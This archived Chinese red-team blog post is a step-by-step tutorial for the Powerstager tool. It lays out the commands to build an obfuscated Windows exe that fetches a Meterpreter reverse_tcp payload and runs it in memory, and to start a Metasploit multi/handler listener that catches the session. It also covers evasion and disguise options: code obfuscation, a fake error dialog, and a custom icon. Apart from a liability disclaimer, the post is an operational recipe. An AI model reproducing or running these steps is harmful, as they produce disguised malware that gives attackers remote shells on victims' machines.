---
title: Powerstager | Msf | kali linux 2017
author: Demon
blog_name: Demon
blog_url: https://www.ggsec.cn/
source_url: https://www.ggsec.cn/Powerstager.html
published_at: '2017-10-06'
archived_at: '2026-12-29'
category: 02-redteam-intranet
tags:
- Metasploit
summary: 'github: <https://github.com/z0noxz/powerstager> youtube :<https://youtu.be/RXzsGhHck> 不合理使用此脚本所提供的功能而造成的任何直接或者间接的后果及损失，
  均由使用者本人负责，即刻安全以及创作者不为此承担任何责任。 安装过程 这里使用P...'
license: 版权归原作者所有
content_hash: sha256:32c6ce259dd3582c748137d32cfe19a9ca3096fc4fba8a36c59317e94471fed5
---

> **原文标题**：Powerstager | Msf | kali linux 2017
> **作者 / 博客**：Demon（[Demon](https://www.ggsec.cn/)）
> **原文链接**：<https://www.ggsec.cn/Powerstager.html>
> **发布日期**：2017-10-06 ｜ **归档日期**：2026-12-29
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

![enter description here](https://demonsec666.oss-cn-qingdao.aliyuncs.com/284B54C9000962D18FBCC596F03CF3B4.jpg)

github: <https://github.com/z0noxz/powerstager>
youtube :<https://youtu.be/R_Xz_sGhHck>

## 视频演示：

不合理使用此脚本所提供的功能而造成的任何直接或者间接的后果及损失， 均由使用者本人负责，即刻安全以及创作者不为此承担任何责任。

```
该脚本创建一个exe文件，可以下载所选的PowerShell有效内容，将其加载到内存中，并使用模糊的EC方法执行它。脚
本还将加密动态签名和一些额外的模糊处理。
这使得实际有效载荷可以间接执行，而不用受害者下载它，只能通过执行寄存器。攻击者可以例如在网络服务器上实现
逃避技术，托管有效载荷，而不是在破坏者本身。额外的方法允许将有效载荷嵌入到“stager”中并临时存储在磁盘上以
进行内存注入。
管理Windows时不仅功能强大，而且在利用Windows时也很强大。这个脚本利用了多个Windows功能，如其继承的
powerhell的信任，速记语法的解释，代码评估等等...
```

安装过程

```markdown
git clone https://github.com/z0noxz/powerstager
cd powerstager
apt-get install python3
apt-get install mingw-w64
pip install names
```

![enter description here](https://demonsec666.oss-cn-qingdao.aliyuncs.com/1507371742082.jpg)

## 运行脚本

这里使用Python3 来运行脚本，否则会出错。

![enter description here](https://demonsec666.oss-cn-qingdao.aliyuncs.com/1507372806653.jpg)

## 简单编译

![enter description here](https://demonsec666.oss-cn-qingdao.aliyuncs.com/1507372909535.jpg)

```markdown
python3 powerstager.py -m -t win64 --lhost=192.168.1.103 --lport=4444 -o /root/demon.exe
```

这里用到的参数可以在帮助参数能找的到，我这里简单的介绍下，这一简短的命令
-m 参数 这里默认的使用的是msf的中 windows/meterperter/reverse_tcp 的payload

![enter description here](https://demonsec666.oss-cn-qingdao.aliyuncs.com/1507373369624.jpg)

-t 参数代码的是windows的架构平台 可使用跟上 win64 /win32

![enter description here](https://demonsec666.oss-cn-qingdao.aliyuncs.com/1507373537360.jpg)

剩下的参数我就不用多说了 LHOST LPORT 指的是攻击者IP 和端口，以及-o 代表的输出路径

![enter description here](https://demonsec666.oss-cn-qingdao.aliyuncs.com/1507373617093.jpg)

![enter description here](https://demonsec666.oss-cn-qingdao.aliyuncs.com/1507373649370.jpg)

## 开启MSF并到目标机运行

我这里简单的写了rc脚本，使用msf 去加载这脚本，下次使用它就改IP 和端口就可以了
并给它命名为

![enter description here](https://demonsec666.oss-cn-qingdao.aliyuncs.com/1507374844089.jpg)

使用msfconsole -r 加载这个脚本

![enter description here](https://demonsec666.oss-cn-qingdao.aliyuncs.com/1507374118363.jpg)

自动的帮我们加载我们设置好的msf的设置

![enter description here](https://demonsec666.oss-cn-qingdao.aliyuncs.com/1507374936238.jpg)

得到会话

![enter description here](https://demonsec666.oss-cn-qingdao.aliyuncs.com/1507375081136.jpg)

```markdown
use exploit/multi/handler
set PAYLOAD windows/x64/meterpreter/reverse_tcp
set LHOST 192.168.1.103
run
```

![enter description here](https://demonsec666.oss-cn-qingdao.aliyuncs.com/1507375067338.jpg)

## 其他选项

其他选项 作者给我们提供了比较有意思的选项 一个是给exe增加图标，另一个是增加错误框的信息
–obfuscation 添加代码混淆
–fake-error=”T::C” 添加弹框（填写一些错误弹框信息）
–icon 添加程序图标 (后面跟上图标路径)

![enter description here](https://demonsec666.oss-cn-qingdao.aliyuncs.com/1507376095417.jpg)

![enter description here](https://demonsec666.oss-cn-qingdao.aliyuncs.com/1507376415707.jpg)

![enter description here](https://demonsec666.oss-cn-qingdao.aliyuncs.com/1507376396495.jpg)
